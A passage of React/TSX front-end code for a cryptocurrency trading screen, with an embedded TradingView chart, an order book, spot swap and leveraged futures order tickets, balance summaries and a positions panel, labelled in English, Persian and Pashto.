                        ? (theme === 'light' ? 'text-emerald-600' : 'text-emerald-400') 
                        : (theme === 'light' ? 'text-rose-600' : 'text-rose-400')
                    }`}>
                      {tradeStats.changeDisplay}
                    </span>
                  </div>
                  <div className={`h-3 w-px ${theme === 'light' ? 'bg-[#e5e5ea]' : 'bg-white/10'}`} />

                  {/* 24h Volume */}
                  <div className="flex items-center gap-1.5">
                    <span className={`text-[9px] uppercase font-medium tracking-wider font-sans ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>{lang === 'ps' ? 'د ۲۴ ساعت حجم' : lang === 'fa' ? 'حجم ۲۴ ساعته' : '24h Volume'}</span>
                    <span className={`font-mono text-[11px] sm:text-xs font-medium ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>{tradeStats.volumeDisplay}</span>
                  </div>
                  <div className={`h-3 w-px ${theme === 'light' ? 'bg-[#e5e5ea]' : 'bg-white/10'}`} />

                  {/* Open Interest */}
                  <div className="flex items-center gap-1.5">
                    <span className={`text-[9px] uppercase font-medium tracking-wider font-sans ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>{lang === 'ps' ? 'خلاصې معاملې' : lang === 'fa' ? 'موقعیت‌های باز' : 'Open Interest'}</span>
                    <span className={`font-mono text-[11px] sm:text-xs font-medium ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>{tradeStats.openInterestDisplay}</span>
                  </div>
                  <div className={`h-3 w-px ${theme === 'light' ? 'bg-[#e5e5ea]' : 'bg-white/10'}`} />

                  {/* Funding / Timer */}
                  <div className="flex items-center gap-1.5">
                    <span className={`text-[9px] uppercase font-medium tracking-wider font-sans ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>{lang === 'ps' ? 'فنډینګ نرخ' : lang === 'fa' ? 'نرخ فاندینگ' : 'Funding'}</span>
                    <FundingBadge symbol={selectedMarket.symbol} />
                  </div>
                </div>
              </div>
              
              {/* Column 1: Live Chart Container (Active in 'chart' mobile tab, always visible on desktop) */}
              <div 
                className={`col-span-12 lg:col-span-8 order-1 lg:order-1 bg-transparent p-0 sm:p-3 lg:p-5 flex-col justify-between border-b lg:border-b-0 lg:border-r rounded-none shadow-none ring-0 relative overflow-hidden h-[480px] sm:h-[560px] lg:h-[660px] ${
                  mobileTradeViewTab === 'chart' ? 'flex' : 'hidden md:flex'
                } ${
                  theme === 'light' ? 'border-[#e5e5ea]' : 'border-white/10'
                }`} 
                id="tradingview-large-container"
              >
                {/* Subtle top edge specular highlight in dark mode */}
                {theme !== 'light' && (
                  <div className="pointer-events-none absolute inset-x-0 top-0 h-px bg-gradient-to-r from-transparent via-white/15 to-transparent" />
                )}

                {/* Embedded TradingView iframe container with Sharp Corners */}
                <div className={`w-full rounded-none border-x-0 sm:border-x border-y sm:border-y overflow-hidden relative flex-1 min-h-[340px] shadow-inner ${
                  theme === 'light' ? 'bg-white border-[#e5e5ea]' : 'bg-[#0a0a0c] border-white/10'
                }`}>
                  <button
                    type="button"
                    onClick={() => setIsChartFullscreenMobile(true)}
                    className="absolute top-2 right-2 z-20 p-1.5 sm:p-2 rounded-xl bg-black/70 hover:bg-black/90 text-white border border-white/20 backdrop-blur-md transition-all shadow-md cursor-pointer flex items-center justify-center active:scale-95"
                    title={lang === 'fa' ? 'تمام‌صفحه' : 'Fullscreen'}
                  >
                    <Maximize2 className="w-3.5 h-3.5" />
                  </button>

                  <iframe
                    src={`https://s.tradingview.com/widgetembed/?frameElementId=tradingview_chart&symbol=${getTradingViewSymbol(selectedMarket.symbol)}&interval=D&hidesidetoolbar=1&symboledit=1&saveimage=1&toolbarbg=${theme === 'light' ? 'ffffff' : 'f1f3f6'}&studies=%5B%5D&theme=${theme === 'light' ? 'light' : 'dark'}&style=1&timezone=Etc%2FUTC&studies_overrides=%7B%7D&overrides=%7B%7D&enabled_features=%5B%5D&disabled_features=%5B%5D&locale=en`}
                    style={{ width: '100%', height: '100%', border: 'none', position: 'absolute', top: 0, left: 0 }}
                    title="TradingView Live Chart"
                    allowFullScreen
                  />
                </div>
              </div>

              {/* Column 2: Order Book (Visible in 'chart' mobile tab below chart, and in 'panel' mobile tab beside ticket, always visible on desktop) */}
              <div className={`order-2 lg:order-2 border-b lg:border-b-0 border-r h-[560px] sm:h-[620px] lg:h-[660px] rounded-none overflow-hidden ${
                mobileTradeViewTab === 'chart' ? 'col-span-12 lg:col-span-2 block' : 'col-span-6 lg:col-span-2 block'
              } ${
                theme === 'light' ? 'bg-white border-[#e5e5ea]' : 'bg-transparent border-white/10'
              }`}>
                <OrderBook market={selectedMarket} />
              </div>

              {/* Column 3: Active Trading Ticket Panel (Active in 'panel' mobile tab, always visible on desktop) */}
              <div 
                className={`col-span-6 lg:col-span-2 order-3 lg:order-3 border-0 border-b lg:border-b-0 rounded-none p-2 sm:p-4 lg:p-5 flex-col justify-start space-y-3 shadow-none ring-0 h-[560px] sm:h-[620px] lg:h-[660px] overflow-y-auto relative ${
                  mobileTradeViewTab === 'panel' ? 'flex' : 'hidden md:flex'
                } ${
                  theme === 'light' ? 'bg-white border-[#e5e5ea]' : 'bg-transparent border-white/10'
                }`} 
                id="active-trading-ticket-panel"
              >
                {/* Subtle top edge specular highlight */}
                {theme !== 'light' && (
                  <div className="pointer-events-none absolute inset-x-0 top-0 h-px bg-gradient-to-r from-transparent via-white/15 to-transparent" />
                )}

                <div className="space-y-3 text-xs">
                  {/* 1. SPOT & SWAP TICKET (100% REAL BLOCKCHAIN DEX INTEGRATED) */}
                  {tradingCategory === 'spot' ? (
                    <div className="space-y-3 animate-fade-in" id="spot-swap-ticket">
                      
                      {/* Quick Direction Toggle (Buy / Sell) - Icons Removed */}
                      <div className="grid grid-cols-2 gap-1.5">
                        <button
                          type="button"
                          onClick={() => {
                            if (spotFromCoin !== 'USDT') {
                              const target = spotFromCoin;
                              setSpotFromCoin('USDT');
                              setSpotToCoin(target);
                            }
                          }}
                          className={`py-1.5 px-2 rounded text-xs font-semibold transition-all cursor-pointer flex items-center justify-center ${
                            spotFromCoin === 'USDT'
                              ? 'bg-emerald-600 text-white shadow-sm'
                              : theme === 'light'
                                ? 'bg-[#f2f2f7] text-[#6e6e73] hover:text-[#1d1d1f]'
                                : 'bg-white/5 text-[#86868b] hover:text-white'
                          }`}
                        >
                          <span>{lang === 'fa' ? 'خرید' : 'Buy'}</span>
                        </button>
                        <button
                          type="button"
                          onClick={() => {
                            if (spotFromCoin === 'USDT') {
                              const target = spotToCoin === 'USDT' ? 'BNB' : spotToCoin;
                              setSpotFromCoin(target);
                              setSpotToCoin('USDT');
                            }
                          }}
                          className={`py-1.5 px-2 rounded text-xs font-semibold transition-all cursor-pointer flex items-center justify-center ${
                            spotFromCoin !== 'USDT'
                              ? 'bg-rose-600 text-white shadow-sm'
                              : theme === 'light'
                                ? 'bg-[#f2f2f7] text-[#6e6e73] hover:text-[#1d1d1f]'
                                : 'bg-white/5 text-[#86868b] hover:text-white'
                          }`}
                        >
                          <span>{lang === 'fa' ? 'فروش' : 'Sell'}</span>
                        </button>
                      </div>

                      {/* 1. Pay Card (Separate Card, No Slider) */}
                      <div className={`p-3 rounded-xl border space-y-2 ${
                        theme === 'light' 
                          ? 'bg-[#f8f8fa] border-[#e5e5ea]' 
                          : 'bg-[#18181b]/90 border-white/10'
                      }`}>
                        <div className="flex justify-between items-center text-[10px]">
                          <span className={theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}>
                            {lang === 'fa' ? 'پرداخت' : 'Pay'}
                          </span>
                          <div className="flex items-center gap-1">
                            <span className={theme === 'light' ? 'text-[#86868b]' : 'text-[#86868b]'}>
                              {lang === 'fa' ? 'موجودی:' : 'Bal:'}
                            </span>
                            <span className={`font-mono text-[11px] font-semibold ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                              {spotFromBalance.toLocaleString('en-US', { maximumFractionDigits: spotFromCoin === 'USDT' || spotFromCoin === 'USDC' ? 2 : 5 })}
                            </span>
                          </div>
                        </div>

                        <div className="flex items-center justify-between gap-2">
                          <input
                            type="number"
                            step="any"
                            min="0"
                            placeholder="0.00"
                            value={spotAmount}
                            onChange={(e) => {
                              const val = e.target.value;
                              setSpotAmount(val);
                              const num = parseFloat(val);
                              if (!isNaN(num) && spotFromBalance > 0) {
                                setSpotPercentage(Math.min(100, Math.max(0, Math.round((num / spotFromBalance) * 100))));
                              } else {
                                setSpotPercentage(0);
                              }
                            }}
                            className={`w-full text-base font-mono font-semibold bg-transparent focus:outline-none ${
                              theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'
                            }`}
                          />
                        </div>
                      </div>

                      {/* Percentage Slider (Between Pay and Receive, Without Card) */}
                      <div className="space-y-1 pt-0.5 pb-0.5">
                        <div className="flex justify-end items-center text-[10px]">
                          <span className={`font-mono font-semibold ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                            {spotPercentage}%
                          </span>
                        </div>
                        <input
                          type="range"
                          min="0"
                          max="100"
                          step="1"
                          value={spotPercentage}
                          onChange={(e) => {
                            const pct = Number(e.target.value);
                            setSpotPercentage(pct);
                            if (spotFromBalance > 0) {
                              const decimals = spotFromCoin === 'USDT' || spotFromCoin === 'USDC' ? 2 : 4;
                              setSpotAmount(((spotFromBalance * pct) / 100).toFixed(decimals));
                            } else {
                              setSpotAmount('0');
                            }
                          }}
                          className={`w-full h-1.5 rounded-full cursor-pointer accent-[#0071e3] ${
                            theme === 'light' ? 'bg-[#e5e5ea]' : 'bg-[#27272a]'
                          }`}
                        />
                      </div>

                      {/* 2. Receive Card (Separate Card) */}
                      <div className={`p-3 rounded-xl border space-y-2 ${
                        theme === 'light' 
                          ? 'bg-[#f8f8fa] border-[#e5e5ea]' 
                          : 'bg-[#18181b]/90 border-white/10'
                      }`}>
                        <div className="flex justify-between items-center text-[10px]">
                          <span className={theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}>
                            {lang === 'fa' ? 'دریافت' : 'Receive'}
                          </span>
                          <div className="flex items-center gap-1">
                            <span className={theme === 'light' ? 'text-[#86868b]' : 'text-[#86868b]'}>
                              {lang === 'fa' ? 'موجودی:' : 'Bal:'}
                            </span>
                            <span className={`font-mono text-[11px] font-semibold ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                              {spotToBalance.toLocaleString('en-US', { maximumFractionDigits: spotToCoin === 'USDT' || spotToCoin === 'USDC' ? 2 : 5 })}
                            </span>
                          </div>
                        </div>

                        <div className="flex items-center justify-between gap-2">
                          <input
                            type="text"
                            readOnly
                            placeholder="0.00"
                            value={spotCalculatedReceiveAmount > 0 ? (spotToCoin === 'USDT' || spotToCoin === 'USDC' ? spotCalculatedReceiveAmount.toFixed(2) : spotCalculatedReceiveAmount.toFixed(5)) : ''}
                            className={`w-full text-base font-mono font-semibold bg-transparent focus:outline-none cursor-default ${
                              theme === 'light' ? 'text-emerald-600' : 'text-emerald-400'
                            }`}
                          />
                        </div>
                      </div>

                      {/* Fee Breakdown (Rate removed, No Card) */}
                      <div className={`flex justify-between items-center text-[10px] py-0.5 ${
                        theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'
                      }`}>
                        <span>{lang === 'fa' ? 'کارمزد:' : 'Fee:'}</span>
                        <span className={`font-mono font-medium ${theme === 'light' ? 'text-[#0071e3]' : 'text-[#2997ff]'}`}>
                          ~0.0007 BNB
                        </span>
                      </div>

                      {/* Active Progress Status Banner */}
                      {isProcessingSpotTrade && (
                        <div className="p-2.5 rounded-lg bg-amber-500/10 border border-amber-500/30 text-amber-300 text-xs space-y-1 animate-pulse">
                          <div className="flex items-center gap-2 font-semibold text-amber-400">
                            <RefreshCw className="w-4 h-4 animate-spin text-amber-400" />
                            <span>{spotSwapProgressMsg || (lang === 'fa' ? 'در حال ثبت در شبکه بلاکچین...' : 'Processing on blockchain...')}</span>
                          </div>
                          <p className="text-[10px] text-amber-200/80">
                            {lang === 'fa' 
                              ? 'تراکنش با کلید خصوصی امضا شده و به ماینرهای بلاکچین بایننس برای تایید رسمی ارسال می‌شود...' 
                              : 'Signing cryptographically & broadcasting to Binance Smart Chain validators...'}
                          </p>
                        </div>
                      )}

                      {/* Action Button */}
                      {spotFromBalance <= 0 ? (
                        <button
                          type="button"
                          onClick={() => {
                            setDepositAsset(spotFromCoin);
                            setActiveDrawer('deposit');
                          }}
                          className="w-full py-2.5 rounded-lg bg-[#0071e3] hover:bg-[#0077ed] active:scale-[0.98] text-white font-semibold text-xs transition-all flex items-center justify-center gap-1.5 cursor-pointer shadow-sm"
                        >
                          <ArrowDownLeft className="w-4 h-4" />
                          <span>{lang === 'fa' ? 'افزایش موجودی و واریز' : 'Deposit'}</span>
                        </button>
                      ) : parseFloat(spotAmount) > spotFromBalance ? (
                        <button
                          type="button"
                          disabled
                          className="w-full py-2.5 rounded-lg bg-zinc-600/50 text-zinc-400 font-semibold text-xs cursor-not-allowed flex items-center justify-center gap-1.5"
                        >
                          <AlertCircle className="w-4 h-4 text-amber-400" />
                          <span>{lang === 'fa' ? 'موجودی کافی نیست' : 'Insufficient Balance'}</span>
                        </button>
                      ) : (
                        <button
                          type="button"
                          disabled={isProcessingSpotTrade || !parseFloat(spotAmount)}
                          onClick={() => handleExecuteSpotSwap()}
                          className={`w-full py-2.5 rounded-lg font-bold text-xs transition-all flex items-center justify-center cursor-pointer shadow-sm ${
                            !parseFloat(spotAmount)
                              ? 'bg-zinc-600/50 text-zinc-400 cursor-not-allowed'
                              : 'bg-[#0071e3] hover:bg-[#0077ed] text-white active:scale-[0.98]'
                          }`}
                        >
                          {isProcessingSpotTrade ? (
                            <span>{spotSwapProgressMsg || (lang === 'fa' ? 'در حال ثبت در شبکه بلاکچین...' : 'Processing...')}</span>
                          ) : (
                            <span>{spotFromCoin === 'USDT' ? (lang === 'fa' ? 'خرید' : 'Buy') : (lang === 'fa' ? 'فروش' : 'Sell')}</span>
                          )}
                        </button>
                      )}
                    </div>
                  ) : (
                    <>
                      {/* Order Type Control (No Card) */}
                      <div className={`flex items-center gap-4 border-b pb-1 text-xs ${
                        theme === 'light' ? 'border-[#e5e5ea]' : 'border-white/10'
                      }`}>
                        <button
                          type="button"
                          onClick={() => setTradeMode('market')}
                          className={`pb-1 font-semibold transition-colors cursor-pointer border-b-2 ${
                            tradeMode === 'market'
                              ? theme === 'light' ? 'border-[#0071e3] text-[#0071e3]' : 'border-blue-500 text-blue-400'
                              : theme === 'light' ? 'border-transparent text-[#6e6e73]' : 'border-transparent text-[#86868b]'
                          }`}
                        >
                          Market
                        </button>
                        <button
                          type="button"
                          onClick={() => setTradeMode('limit')}
                          className={`pb-1 font-semibold transition-colors cursor-pointer border-b-2 ${
                            tradeMode === 'limit'
                              ? theme === 'light' ? 'border-[#0071e3] text-[#0071e3]' : 'border-blue-500 text-blue-400'
                              : theme === 'light' ? 'border-transparent text-[#6e6e73]' : 'border-transparent text-[#86868b]'
                          }`}
                        >
                          Limit
                        </button>
                      </div>

                      {/* Conditional Limit Fields (No Card) */}
                      {tradeMode === 'limit' && (
                        <div className="space-y-2 py-1 text-xs">
                          <div className="grid grid-cols-2 gap-1.5">
                            <button 
                              type="button"
                              onClick={() => setPendingType('buy')}
                              className={`py-1.5 rounded text-xs font-bold cursor-pointer transition-all ${
                                pendingType === 'buy' 
                                  ? 'bg-emerald-600 text-white shadow-sm' 
                                  : theme === 'light' ? 'bg-[#f2f2f7] text-[#6e6e73]' : 'bg-white/5 text-[#86868b]'
                              }`}
                            >
                              Long
                            </button>
                            <button 
                              type="button"
                              onClick={() => setPendingType('sell')}
                              className={`py-1.5 rounded text-xs font-bold cursor-pointer transition-all ${
                                pendingType === 'sell' 
                                  ? 'bg-rose-600 text-white shadow-sm' 
                                  : theme === 'light' ? 'bg-[#f2f2f7] text-[#6e6e73]' : 'bg-white/5 text-[#86868b]'
                              }`}
                            >
                              Short
                            </button>
                          </div>

                          <div className="space-y-1">
                            <label className={`text-[10px] uppercase font-medium ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>
                              Price
                            </label>
                            <input 
                              type="number"
                              placeholder={selectedMarket.price.toString()}
                              value={pendingLimitPrice}
                              onChange={(e) => setPendingLimitPrice(e.target.value)}
                              className={`w-full text-xs px-2.5 py-1.5 rounded border focus:outline-none font-mono ${
                                theme === 'light' ? 'bg-white border-[#d1d1d6] text-[#1d1d1f]' : 'bg-[#1c1c1f] border-white/10 text-white'
                              }`}
                            />
                          </div>
                        </div>
                      )}

                      {/* Margin Mode (Cross / Isolated) & Leverage (1x to 150x with 10 options) */}
                      <div className="space-y-2 py-1">
                        <div className="flex items-center justify-between gap-2">
                          {/* Cross / Isolated Toggle */}
                          <div className={`flex items-center p-0.5 rounded-lg border ${
                            theme === 'light' ? 'bg-[#f2f2f7] border-[#e5e5ea]' : 'bg-white/5 border-white/10'
                          }`}>
                            <button
                              type="button"
                              onClick={() => setFuturesMarginMode('cross')}
                              className={`px-3 py-1 rounded-md text-xs font-semibold transition-all cursor-pointer ${
                                futuresMarginMode === 'cross'
                                  ? 'bg-[#0071e3] text-white shadow-sm'
                                  : theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'
                              }`}
                            >
                              Cross
                            </button>
                            <button
                              type="button"
                              onClick={() => setFuturesMarginMode('isolated')}
                              className={`px-3 py-1 rounded-md text-xs font-semibold transition-all cursor-pointer ${
                                futuresMarginMode === 'isolated'
                                  ? 'bg-[#0071e3] text-white shadow-sm'
                                  : theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'
                              }`}
                            >
                              Isolated
                            </button>
                          </div>

                          {/* Leverage Dropdown */}
                          <div className="flex items-center gap-1.5">
                            <span className={`text-[11px] font-medium ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>
                              {lang === 'fa' ? 'اهرم:' : 'Lev:'}
                            </span>
                            <select
                              value={futuresLeverage}
                              onChange={(e) => setFuturesLeverage(Number(e.target.value))}
                              className={`px-2 py-1 rounded-md text-xs font-bold font-mono border cursor-pointer focus:outline-none ${
                                theme === 'light'
                                  ? 'bg-white border-[#d1d1d6] text-[#0071e3]'
                                  : 'bg-[#1c1c1f] border-white/10 text-[#2997ff]'
                              }`}
                            >
                              {LEVERAGE_OPTIONS.map((lev) => (
                                <option key={lev} value={lev}>
                                  {lev}x
                                </option>
                              ))}
                            </select>
                          </div>
                        </div>
                      </div>

                      {/* Margin & Leverage Indicators (No Card) */}
                      <div className="py-1 text-[10px] space-y-1">
                        <div className={`flex justify-between ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>
                          <span>{currentT.leverage}</span>
                          <span className={`font-mono font-semibold ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                            {futuresLeverage}x ({futuresMarginMode === 'cross' ? 'Cross' : 'Isolated'})
                          </span>
                        </div>
                        <div className={`flex justify-between ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>
                          <span>{lang === 'ps' ? 'اړین مارجین' : lang === 'fa' ? 'مارجین مورد نیاز' : 'Req. Margin'}</span>
                          <span className={`font-mono font-semibold ${theme === 'light' ? 'text-[#0071e3]' : 'text-[#2997ff]'}`}>
                            ${marginRequired.toLocaleString('en-US', { minimumFractionDigits: 2 })}
                          </span>
                        </div>
                      </div>

                      {/* Action Buttons: Long & Short (Icons Removed) */}
                      {tradeMode === 'market' ? (
                        <div className="grid grid-cols-2 gap-1.5 pt-1">
                          <button
                            type="button"
                            onClick={() => handleExecuteTrade('buy')}
                            className="btn-trade-buy py-2.5 px-2 rounded-lg bg-emerald-500 hover:bg-emerald-600 active:scale-[0.98] !text-white font-bold text-xs transition-all flex flex-row items-center justify-center cursor-pointer shadow-sm"
                            style={{ color: '#ffffff' }}
                          >
                            <span className="!text-white font-bold text-white" style={{ color: '#ffffff' }}>Long</span>
                          </button>
                          <button
                            type="button"
                            onClick={() => handleExecuteTrade('sell')}
                            className="btn-trade-sell py-2.5 px-2 rounded-lg bg-rose-500 hover:bg-rose-600 active:scale-[0.98] !text-white font-bold text-xs transition-all flex flex-row items-center justify-center cursor-pointer shadow-sm"
                            style={{ color: '#ffffff' }}
                          >
                            <span className="!text-white font-bold text-white" style={{ color: '#ffffff' }}>Short</span>
                          </button>
                        </div>
                      ) : (
                        <button
                          type="button"
                          onClick={handlePlacePending}
                          className="w-full py-2.5 rounded-lg bg-[#0071e3] hover:bg-[#0077ed] active:scale-[0.98] text-white text-xs font-bold transition-all shadow-sm flex items-center justify-center cursor-pointer"
                        >
                          <span className="text-white font-bold">{pendingType === 'buy' ? 'Place Long' : 'Place Short'}</span>
                        </button>
                      )}
                    </>
                  )}
                </div>

                {/* Divider */}
                <div className={`border-t ${theme === 'light' ? 'border-[#e5e5ea]' : 'border-white/5'} pt-1`} />

                {/* Spot, Equity, and Perps Overview (No Cards) */}
                <div className="space-y-2 py-1 text-xs" id="inner-balance-summary-scroll-container">
                  <div className="space-y-1">
                    <div className={`flex justify-between items-center ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>
                      <span>{currentT.equity || (lang === 'ps' ? 'ټوله پانګه' : lang === 'fa' ? 'سرمایه کل' : 'Equity')}</span>
                      <span className={`font-mono text-xs font-semibold ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>${currentEquity.toLocaleString('en-US', { minimumFractionDigits: 2 })}</span>
                    </div>
                    <div className={`flex justify-between items-center ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>
                      <span>{lang === 'ps' ? 'سپاټ' : lang === 'fa' ? 'اسپات و دارایی نقدی' : 'Spot Portfolio'}</span>
                      <span className={`font-mono text-xs font-semibold ${theme === 'light' ? 'text-[#0071e3]' : 'text-[#2997ff]'}`}>${spotPortfolioUsd.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}</span>
                    </div>
                    <div className={`flex justify-between items-center ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>
                      <span>{lang === 'ps' ? 'فیوچرز' : lang === 'fa' ? 'معاملات اهرم‌دار' : 'Perps'}</span>
                      <span className={`font-mono text-xs ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>${activeBalance.toLocaleString('en-US', { minimumFractionDigits: 2 })}</span>
                    </div>
                  </div>

                  <div className="space-y-1 pt-1 border-t border-white/5">
                    <div className={`text-[10px] font-semibold uppercase tracking-wider pb-0.5 ${
                      theme === 'light' ? 'text-[#0071e3]' : 'text-[#2997ff]'
                    }`}>
                      {lang === 'ps' ? 'د حساب مالي وضعیت' : lang === 'fa' ? 'وضعیت حساب معاملاتی' : 'Perps Overview'}
                    </div>
                    <div className="grid grid-cols-2 gap-1.5 text-xs">
                      <div>
                        <span className={`text-[10px] block ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>{currentT.availableCash || (lang === 'ps' ? 'شتون' : lang === 'fa' ? 'موجودی آزاد' : 'Available')}</span>
                        <span className={`font-mono text-xs font-medium ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>${activeBalance.toLocaleString('en-US', { minimumFractionDigits: 2 })}</span>
                      </div>
                      <div>
                        <span className={`text-[10px] block ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>{lang === 'ps' ? 'ناخالصه ګټه/تاوان' : lang === 'fa' ? 'سود/زیان شناور' : 'Unrealized PNL'}</span>
                        <span className={`font-mono text-xs font-semibold ${
                          totalPnl >= 0 
                            ? (theme === 'light' ? 'text-emerald-600' : 'text-emerald-400') 
                            : (theme === 'light' ? 'text-rose-600' : 'text-rose-400')
                        }`}>
                          {totalPnl >= 0 ? '+' : ''}${totalPnl.toFixed(2)}
                        </span>
                      </div>
                      <div>
                        <span className={`text-[10px] block ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>{lang === 'ps' ? 'د مارجین نسبت' : lang === 'fa' ? 'نسبت مارجین' : 'Margin Ratio'}</span>
                        <span className={`font-mono text-xs ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-300'}`}>
                          {activeBalance > 0 ? ((marginRequired / (activeBalance + totalPnl)) * 100).toFixed(2) : '0.00'}%
                        </span>
                      </div>
                      <div>
                        <span className={`text-[10px] block ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>{lang === 'ps' ? 'ساتونکی مارجین' : lang === 'fa' ? 'مارجین تضمینی' : 'Maintenance'}</span>
                        <span className={`font-mono text-xs font-medium ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-300'}`}>${marginRequired.toFixed(2)}</span>
                      </div>
                    </div>
                  </div>
                </div>
              </div>

              {/* Column 4: Positions, Pending, and Closed list (Full-Width Bottom Panel) */}
              <div 
                className={`col-span-12 lg:col-span-12 order-4 lg:order-4 border-t rounded-none px-0 py-3 sm:p-5 lg:p-6 flex-col shadow-none min-h-[390px] relative overflow-hidden ${
                  mobileTradeViewTab === 'chart' ? 'hidden md:flex' : 'flex'
                } ${
                  theme === 'light'
                    ? 'bg-white border-[#e5e5ea]'
                    : 'bg-transparent lg:bg-[#161617]/90 lg:backdrop-blur-2xl border-white/10'
                }`} 
                id="bottom-open-positions-trade-view"
              >
                {/* Subtle top edge specular highlight in dark mode */}
                {theme !== 'light' && (
                  <div className="pointer-events-none absolute inset-x-0 top-0 h-px bg-gradient-to-r from-transparent via-white/15 to-transparent" />
                )}

                <div className={`flex flex-col sm:flex-row sm:items-center justify-between gap-3.5 border-b pb-3.5 mb-4 ${
                  theme === 'light' ? 'border-[#e5e5ea]' : 'border-white/5'
                }`}>
                  {/* Top Header: Positions (or Traded in Spot) */}
                  <div className="flex items-center justify-between w-full sm:w-auto">
                    <div className="flex items-center gap-2.5">
                      <h3 className={`text-base sm:text-lg font-semibold tracking-tight flex items-center gap-2 ${
                        theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'
                      }`}>
                        <span>
                          {tradingCategory === 'spot'
                            ? (lang === 'fa' ? 'سوابق معاملات (اسپات)' : lang === 'ps' ? 'د سپاټ معاملو تاریخچه' : 'Traded Orders')
                            : (currentT.positions || (lang === 'ps' ? 'پوزیشنونه' : lang === 'fa' ? 'پوزیشن‌ها' : 'Positions'))}
                        </span>
                      </h3>
                      <span className={`text-[11px] font-mono px-2 py-0.5 rounded-full font-medium border ${
                        theme === 'light'
                          ? 'bg-[#0071e3]/10 text-[#0071e3] border-[#0071e3]/20'
                          : 'bg-white/10 text-[#2997ff] border-white/10'
                      }`}>
                        {tradingCategory === 'spot'
                          ? `${spotSwapTransactions.length} ${lang === 'fa' ? 'معامله' : 'Traded'}`
                          : `${activePositions.length} ${lang === 'ps' ? 'فعال' : lang === 'fa' ? 'فعال' : 'Active'}`}
                      </span>
                    </div>

                    {tradingCategory !== 'spot' && positionTab === 'open' && activePositions.length > 0 && (
                      <button
                        onClick={onCloseAllPositions}
                        className={`sm:hidden px-3 py-1 rounded-xl text-xs font-semibold transition-all border cursor-pointer flex items-center gap-1.5 active:scale-95 shadow-sm ${
                          theme === 'light'
                            ? 'bg-rose-50 hover:bg-rose-100 text-rose-600 border-rose-200'
                            : 'bg-rose-500/15 hover:bg-rose-500/25 text-rose-400 border-rose-500/25'
                        }`}
                        id="close-all-positions-trade-tab-mobile"
                      >
                        <X className="w-3.5 h-3.5" />
                        <span>{currentT.closeAll}</span>
                      </button>
                    )}
                  </div>

                  {/* Below / Tabs: Open, Closed, History (or Traded in Spot) */}
                  <div className="flex items-center justify-between sm:justify-end gap-3 w-full sm:w-auto">
                    <div className={`flex items-center gap-1 p-1 rounded-xl border backdrop-blur-md overflow-x-auto scrollbar-none ${
                      theme === 'light' ? 'bg-[#f2f2f7] border-[#e5e5ea]' : 'bg-black/40 border-white/10'
                    }`}>
                      {(tradingCategory === 'spot' ? [
                        { id: 'swaps', label: "Traded", count: spotSwapTransactions.length }
                      ] : [
                        { id: 'open', label: "Open", count: activePositions.length },
                        ...(pendingOrders.length > 0 ? [{ id: 'pending', label: "Pending", count: pendingOrders.length }] : []),
                        { id: 'closed', label: "Closed", count: closedPositions.length },
                        { id: 'history', label: "History", count: closedPositions.length + (wallet.transactions || []).length }
                      ]).map(pTab => {
                        const isActive = positionTab === pTab.id;
                        return (
                          <button
                            key={pTab.id}
                            onClick={() => setPositionTab(pTab.id as any)}
                            className={`px-3 sm:px-4 py-1.5 text-xs font-medium rounded-lg transition-all duration-200 cursor-pointer flex items-center gap-1.5 sm:gap-2 whitespace-nowrap ${
                              isActive 
                                ? theme === 'light'
                                  ? 'bg-white text-[#1d1d1f] shadow-sm border border-[#e5e5ea] font-semibold'
                                  : 'bg-[#2c2c2e] text-white shadow-sm ring-1 ring-white/10 font-semibold' 
                                : theme === 'light'
                                  ? 'text-[#6e6e73] hover:text-[#1d1d1f] hover:bg-white/50'
                                  : 'text-[#86868b] hover:text-white hover:bg-white/5'
                            }`}
                          >
                            <span>{pTab.label}</span>
                            <span className={`text-[10px] font-mono px-1.5 sm:px-2 py-0.5 rounded-md ${
                              isActive 
                                ? theme === 'light'
                                  ? 'bg-[#0071e3]/10 text-[#0071e3]'
                                  : 'bg-white/15 text-white' 
                                : theme === 'light'
                                  ? 'bg-[#e5e5ea] text-[#6e6e73]'
                                  : 'bg-white/5 text-[#86868b]'
                            }`}>
                              {pTab.count}
                            </span>
                          </button>
                        );
                      })}
                    </div>

                    {tradingCategory !== 'spot' && positionTab === 'open' && activePositions.length > 0 && (
                      <button
                        onClick={onCloseAllPositions}
